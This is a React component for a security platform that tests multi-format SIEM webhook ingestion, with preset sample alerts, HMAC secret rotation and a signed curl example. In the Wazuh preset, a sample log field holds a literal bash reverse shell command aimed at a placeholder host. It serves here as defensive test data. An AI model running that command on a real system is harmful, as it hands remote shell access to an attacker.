import { useCallback, useEffect, useState } from 'react'
import { apiFetch, formatError, SourceHealthItem, WebhookSecretRotate } from '../api'
import { EmptyState, StatusBanner } from './UiStates'

const PRESET_PAYLOADS: Record<string, Record<string, unknown>> = {
  ocsf: {
    class_uid: 2004,
    category_uid: 2,
    severity_id: 4,
    uid: 'ocsf-demo-001',
    finding_info: {
      title: 'OCSF: Suspicious encoded PowerShell execution',
      desc: 'Detected obfuscated PowerShell command spawning from Office macro.'
    },
    device: { hostname: 'win-fin-04' },
    src_endpoint: { ip: '10.20.30.44' },
    actor: { user: { name: 'finance.user' } },
    attacks: [{ technique: { uid: 'T1059.001' } }],
    observables: [{ name: 'ip', value: '198.51.100.24' }]
  },
  ecs: {
    ecs: { version: '8.11.0' },
    event: { id: 'ecs-demo-001', severity: 75, action: 'credential_dump_attempt' },
    rule: { name: 'ECS: LSASS Memory Read Attempt', description: 'Non-system process opened handle to lsass.exe' },
    host: { name: 'srv-app-02' },
    source: { ip: '10.20.40.15' },
    user: { name: 'svc_deploy' },
    threat: { technique: { id: ['T1003.001'] } }
  },
  wazuh: {
    id: 'wz-demo-001',
    agent: { name: 'lin-web-01', ip: '10.20.10.21' },
    rule: {
      id: '92051',
      level: 12,
      description: 'Wazuh: Potential reverse shell over /dev/tcp',
      mitre: { id: ['T1059.004'] }
    },
    data: { srcip: '203.0.113.55', srcuser: 'www-data' },
    full_log: 'bash -i >& /dev/tcp/203.0.113.55/4444 0>&1'
  },
  splunk: {
    search_name: 'Splunk: Brute Force Followed by Successful Login',
    sid: 'spl-demo-001',
    sourcetype: 'splunk:notable',
    urgency: 'high',
    event: {
      dest: 'idp-gw-01',
      src: '198.51.100.77',
      user: 'admin.ops',
      description: '42 failed logins followed by 1 success within 90 seconds.',
      mitre_techniques: ['T1110.001']
    }
  },
  generic: {
    external_id: 'gen-demo-001',
    title: 'Generic SIEM: Anomalous outbound DNS beacon',
    description: 'High-entropy TXT queries observed every 30s.',
    severity: 'medium',
    host: 'mac-eng-09',
    ip: '10.20.50.19',
    user: 'dev.analyst',
    mitre_techniques: ['T1071.004'],
    iocs: ['beacon.invalid']
  }
}

export default function WebhookIngestTester({ onNotify }: { onNotify?: (msg: string) => void }) {
  const [sources, setSources] = useState<SourceHealthItem[]>([])
  const [sourceId, setSourceId] = useState('')
  const [preset, setPreset] = useState('ocsf')
  const [payloadText, setPayloadText] = useState(JSON.stringify(PRESET_PAYLOADS.ocsf, null, 2))
  const [rotated, setRotated] = useState<WebhookSecretRotate | null>(null)
  const [result, setResult] = useState<{ findingId: string; format: string; title: string } | null>(null)
  const [busy, setBusy] = useState<'ingest' | 'rotate' | null>(null)
  const [error, setError] = useState('')
  const [msg, setMsg] = useState('')

  const loadSources = useCallback(() => {
    apiFetch<SourceHealthItem[]>('/api/v1/sources')
      .then((rows) => {
        setSources(rows)
        setSourceId((cur) => cur || rows[0]?.id || '')
      })
      .catch((err) => setError(formatError(err)))
  }, [])

  useEffect(() => {
    loadSources()
  }, [loadSources])

  const applyPreset = (key: string) => {
    setPreset(key)
    setPayloadText(JSON.stringify(PRESET_PAYLOADS[key], null, 2))
    setResult(null)
  }

  const testIngest = async () => {
    if (!sourceId) return
    setBusy('ingest')
    setError('')
    setMsg('')
    try {
      const parsed = JSON.parse(payloadText) as Record<string, unknown>
      const resp = await apiFetch<{ finding: { id: string; title: string }; detected_format: string }>(
        `/api/v1/ingest/webhook/${encodeURIComponent(sourceId)}?format=auto`,
        {
          method: 'POST',
          body: JSON.stringify(parsed)
        }
      )
      setResult({ findingId: resp.finding.id, format: resp.detected_format, title: resp.finding.title })
      const note = `Ingested ${resp.finding.id} (auto-detected: ${resp.detected_format}).`
      setMsg(note)
      onNotify?.(note)
    } catch (err) {
      setError(formatError(err))
    } finally {
      setBusy(null)
    }
  }

  const rotateSecret = async () => {
    if (!sourceId) return
    setBusy('rotate')
    setError('')
    setMsg('')
    try {
      const res = await apiFetch<WebhookSecretRotate>(
        `/api/v1/sources/${encodeURIComponent(sourceId)}/webhook-secret`,
        { method: 'POST' }
      )
      setRotated(res)
      const note = `Rotated HMAC-SHA256 webhook secret for ${sourceId} (encrypted ML-KEM-768 at rest).`
      setMsg(note)
      onNotify?.(note)
    } catch (err) {
      setError(formatError(err))
    } finally {
      setBusy(null)
    }
  }

  if (sources.length === 0) {
    return (
      <EmptyState
        title="No Federation sources available"
        description="Connect a SIEM / Data Lake integration first so webhook ingestion can route findings into a source."
      />
    )
  }

  const curlSnippet = `TS=$(date +%s)
BODY='${JSON.stringify(PRESET_PAYLOADS[preset] || {})}'
SIG="sha256=$(printf '%s.%s' "$TS" "$BODY" | openssl dgst -sha256 -hmac "${rotated?.webhook_secret || '<YOUR_SECRET>'}" -hex | awk '{print $2}')"
curl -sS -X POST "${window.location.origin}/api/v1/ingest/webhook/${sourceId || '<SOURCE_ID>'}" \\
  -H "Content-Type: application/json" \\
  -H "X-Webhook-Timestamp: $TS" \\
  -H "X-Webhook-Signature: $SIG" \\
  -d "$BODY"`

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: '14px' }}>
      {error && <StatusBanner tone="error" message={error} />}
      {msg && <StatusBanner tone="success" message={msg} />}

      <section className="vg-card" style={{ padding: '16px 18px', display: 'flex', flexDirection: 'column', gap: '12px' }}>
        <div style={{ display: 'flex', flexWrap: 'wrap', justifyContent: 'space-between', alignItems: 'flex-end', gap: '10px' }}>
          <div>
            <h2 className="vg-section-title">SIEM-Agnostic Multi-Format Webhook Ingest</h2>
            <p className="vg-page-sub" style={{ marginTop: '2px' }}>
              Auto-normalizes OCSF, Elastic ECS, Wazuh, Splunk HEC, and Generic JSON. External SIEMs authenticate with HMAC-SHA256 + ±300s timestamp replay guard.
            </p>
          </div>
          <div style={{ display: 'flex', gap: '8px', flexWrap: 'wrap' }}>
            <button type="button" className="vg-btn" disabled={busy !== null} onClick={rotateSecret}>
              {busy === 'rotate' ? 'Rotating…' : 'Rotate HMAC Secret'}
            </button>
            <button type="button" className="vg-btn vg-btn-primary" disabled={busy !== null} onClick={testIngest}>
              {busy === 'ingest' ? 'Ingesting…' : 'Test Ingest'}
            </button>
          </div>
        </div>

        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(220px, 1fr))', gap: '10px' }}>
          <div>
            <label htmlFor="wh-source" style={{ display: 'block', fontSize: '0.75rem', fontWeight: 600, color: 'var(--tx2)', marginBottom: '4px' }}>
              Target Source
            </label>
            <select id="wh-source" className="vg-select" value={sourceId} onChange={(e) => { setSourceId(e.target.value); setRotated(null) }}>
              {sources.map((s) => (
                <option key={s.id} value={s.id}>
                  {s.name} ({s.kind})
                </option>
              ))}
            </select>
          </div>
          <div>
            <label htmlFor="wh-preset" style={{ display: 'block', fontSize: '0.75rem', fontWeight: 600, color: 'var(--tx2)', marginBottom: '4px' }}>
              Payload Preset
            </label>
            <select id="wh-preset" className="vg-select" value={preset} onChange={(e) => applyPreset(e.target.value)}>
              <option value="ocsf">OCSF (Open Cybersecurity Schema Framework)</option>
              <option value="ecs">Elastic ECS (8.x)</option>
              <option value="wazuh">Wazuh Alert JSON</option>
              <option value="splunk">Splunk HEC / Notable Event</option>
              <option value="generic">Generic JSON</option>
            </select>
          </div>
        </div>

        <div>
          <label htmlFor="wh-payload" style={{ display: 'block', fontSize: '0.75rem', fontWeight: 600, color: 'var(--tx2)', marginBottom: '4px' }}>
            Webhook JSON Payload
          </label>
          <textarea
            id="wh-payload"
            className="vg-input font-mono"
            rows={10}
            value={payloadText}
            onChange={(e) => setPayloadText(e.target.value)}
            style={{ width: '100%', fontSize: '0.75rem', lineHeight: 1.45, resize: 'vertical' }}
          />
        </div>

        {result && (
          <div className="vg-panel" style={{ padding: '10px 12px', display: 'flex', flexWrap: 'wrap', gap: '8px', alignItems: 'center', fontSize: '0.8125rem' }}>
            <span className="vg-pill good">format: {result.format}</span>
            <span className="font-mono" style={{ fontSize: '0.75rem', color: 'var(--tx1)' }}>{result.findingId}</span>
            <span style={{ color: 'var(--tx0)' }}>{result.title}</span>
          </div>
        )}
      </section>

      {rotated && (
        <section className="vg-card" style={{ padding: '14px 16px', display: 'flex', flexDirection: 'column', gap: '8px' }}>
          <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', flexWrap: 'wrap', gap: '8px' }}>
            <h3 style={{ margin: 0, fontSize: '0.875rem', fontWeight: 700, color: 'var(--tx0)' }}>One-Time HMAC-SHA256 Secret</h3>
            <span className="vg-pill fair">Shown once · enc:v2-pq</span>
          </div>
          <code className="vg-panel font-mono" style={{ padding: '8px 10px', fontSize: '0.75rem', wordBreak: 'break-all' }}>
            {rotated.webhook_secret}
          </code>
          <p style={{ margin: 0, fontSize: '0.75rem', color: 'var(--tx2)' }}>{rotated.note}</p>
        </section>
      )}

      <section className="vg-card" style={{ padding: '14px 16px', display: 'flex', flexDirection: 'column', gap: '6px' }}>
        <h3 style={{ margin: 0, fontSize: '0.8125rem', fontWeight: 700, color: 'var(--tx1)' }}>External SIEM Example (curl + HMAC-SHA256)</h3>
        <pre className="vg-panel font-mono" style={{ margin: 0, padding: '10px 12px', fontSize: '0.7rem', overflowX: 'auto', color: 'var(--tx1)' }}>
          {curlSnippet}
        </pre>
      </section>
    </div>
  )
}
